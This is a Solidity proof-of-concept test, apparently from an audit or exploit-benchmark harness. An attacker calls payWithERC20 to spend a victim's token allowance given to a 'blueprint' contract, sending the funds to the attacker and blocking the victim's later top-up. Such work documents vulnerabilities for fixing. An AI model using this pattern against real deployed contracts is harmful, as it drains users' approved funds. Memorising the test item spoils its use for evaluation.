// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));

        address victim1 = address(0xBEEF1);
        address victim2 = address(0xBEEF2);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        mockToken.mint(victim1, amount);
        mockToken.mint(victim2, amount);

        vm.prank(victim1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), amount);

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes memory data =
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), amount);

        vm.prank(victim1);
        (bool okBefore,) = _probe("userTopUp", address(blueprint), data);
        assertTrue(okBefore, "legit userTopUp should succeed before attack");

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim2, attacker);

        vm.prank(victim2);
        (bool okAfter,) = _probe("userTopUp", address(blueprint), data);
        assertFalse(okAfter, "victim2 userTopUp should be blocked after front-run");
    }
}
